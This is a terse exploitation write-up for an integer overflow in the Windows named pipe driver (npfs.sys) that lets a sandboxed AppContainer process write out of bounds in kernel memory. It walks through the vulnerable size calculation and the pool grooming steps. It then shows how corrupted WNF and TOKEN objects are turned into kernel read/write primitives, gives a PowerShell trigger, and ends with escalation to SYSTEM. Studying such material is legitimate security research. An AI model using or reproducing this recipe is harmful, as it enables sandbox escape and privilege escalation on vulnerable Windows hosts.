# NPFS Integer Overflow: Named Pipe Path Translation Sandbox Escape

`npfs.sys` `NpTranslateContainerLocalAlias`: AppContainer/restricted process creates pipe w/ `LOCAL\` prefix → driver translates name to include AppContainer SID path → buffer size calc uses `ushort` (16-bit) → overflow to zero → small pool alloc + integer underflow in buffer length → OOB write of up to 0xFFFE bytes (~64 KB) into kernel paged pool. Windows 8.1 through early 2022.

## Indicators

1. 16-bit size arithmetic on `prefixlength + namedpipenamelength + 0x14`; long AppContainer SID + long pipe name wraps to zero
2. Subsequent `+= 2` triggers underflow: `MaximumLength = 0xFFFE` after overflow → 64 KB copy into near-zero-sized allocation
3. Trigger accessible from AppContainer — no additional privileges beyond sandboxed exec

---

## Root Cause

```c
// All size vars are ushort (16-bit unsigned)
v21 = prefixlength + namedpipenamelength + 0x14;
v26.MaximumLength = v21;
if (ifslash) {
    v21 += 2;  // overflow: if v21 was 0xFFFE → 0x0000
    v26.MaximumLength = v21;
}
PoolWithTag = ExAllocatePoolWithTag(PagedPool, v21, 'nFpN');  // tiny alloc
v26.Buffer = PoolWithTag;
if (PoolWithTag) {
    if (ifslash) {
        v26.Buffer = PoolWithTag + 1;
        v26.MaximumLength -= 2;  // underflow: 0 - 2 = 0xFFFE
    }
    // RtlUnicodeStringPrintf copies 0xFFFE bytes into 0x20 pool buffer → massive OOB write
    RtlUnicodeStringPrintf(&v26, L"Sessions\\%ld\\AppContainerNamedObjects\\%wZ\\%wZ\\%wZ", ...);
}
```

Trigger: AppContainer/restricted process, pipe name w/ `LOCAL\` prefix + backslash (`ifslash=1`), name length causing total size to overflow to exactly 0.

---

## Pool Feng Shui: LFH/VS Subsegment Bridging

**Step 1:** Spray 0x20 paged pool objects via `NtRegisterThreadTerminatePort` → fill LFH subsegments → force new segment alloc.

**Step 2:** Spray `_TOKEN` + `_WNF_STATE_DATA` into VS subsegments adjacent to LFH subsegment (same paged pool segment).

**Step 3:** Pre-spray 0xD0 pool holes to absorb `_WNF_NAME_INSTANCES` objects that would disrupt VS layout.

**Step 4:** Create crafted pipe from AppContainer → alloc lands in LFH hole → 0xFFFE byte OOB write overflows through LFH into adjacent VS subsegment → corrupts `_WNF_STATE_DATA` + `_TOKEN`.

---

## Arbitrary Read/Write Primitives

**Manager: `_WNF_STATE_DATA`** — limited r/w up to 0x1000 bytes via WNF state query/update APIs; initial primitive for controlled pointer manipulation.

**Worker: `_TOKEN`:**
```c
// Arbitrary write: NtSetInformationToken w/ TokenDefaultDacl
// SepAppendDefaultDacl performs memcpy to pointer inside TOKEN
NtSetInformationToken(token, TokenDefaultDacl, payload_buf, payload_len);

// Arbitrary read: NtQueryInformationToken w/ TokenBnoIsolation
// BnoIsolationHandlesEntry->IsolationPrefix.Buffer read via memcpy
NtQueryInformationToken(token, TokenBnoIsolation, out_buf, out_len, &ret);
```

---

## Trigger

```powershell
# Pipe name length: len(AppContainer SID path) + len("LOCAL\<name>\") + 0x14 == 0x10000 (mod 0x10000)
$pipeName = "LOCAL\" + "A" * <calculated_length> + "\"
[System.IO.Pipes.NamedPipeServerStream]::new($pipeName)
# → triggers NpTranslateContainerLocalAlias → OOB write into kernel paged pool
# BSOD w/ DRIVER_CORRUPTED_EXPOOL before heap layout tuned; no crash after = controlled exploitation
```

---

## Validation

**CONFIRM:** From AppContainer, create pipe producing path length that overflows `ushort` → kernel pool corruption crash (BSOD) confirms OOB write.

**EXPLOIT:** After arb r/w via `_TOKEN` primitives → overwrite `Token->Privileges.Enabled` to enable `SeDebugPrivilege`, or replace calling process `_TOKEN` SID w/ SYSTEM's.

**POC:** `whoami` from within sandbox after exploitation → `nt authority\system`.

---

## Key Takeaways

- 16-bit int overflow in kernel path-length calc = recurring Windows driver vuln; `ushort` arithmetic on concatenated Unicode strings dangerous when AppContainer SID paths can be long
- LFH/VS subsegment bridging converts large OOB write → controlled primitive; placing `_WNF_STATE_DATA` + `_TOKEN` adjacent to small LFH alloc = key for stable exploitation
- `_TOKEN` objects = powerful kernel r/w gadgets via `NtSetInformationToken(TokenDefaultDacl)` + `NtQueryInformationToken(TokenBnoIsolation)` once pointer fields corrupted
- Bug only reachable from AppContainer (`LOCAL\` prefix only translated for sandboxed processes)
- LFH-to-VS subsegment bridging broadly applicable for any Windows kernel pool overflow where size exceeds LFH subsegment boundary
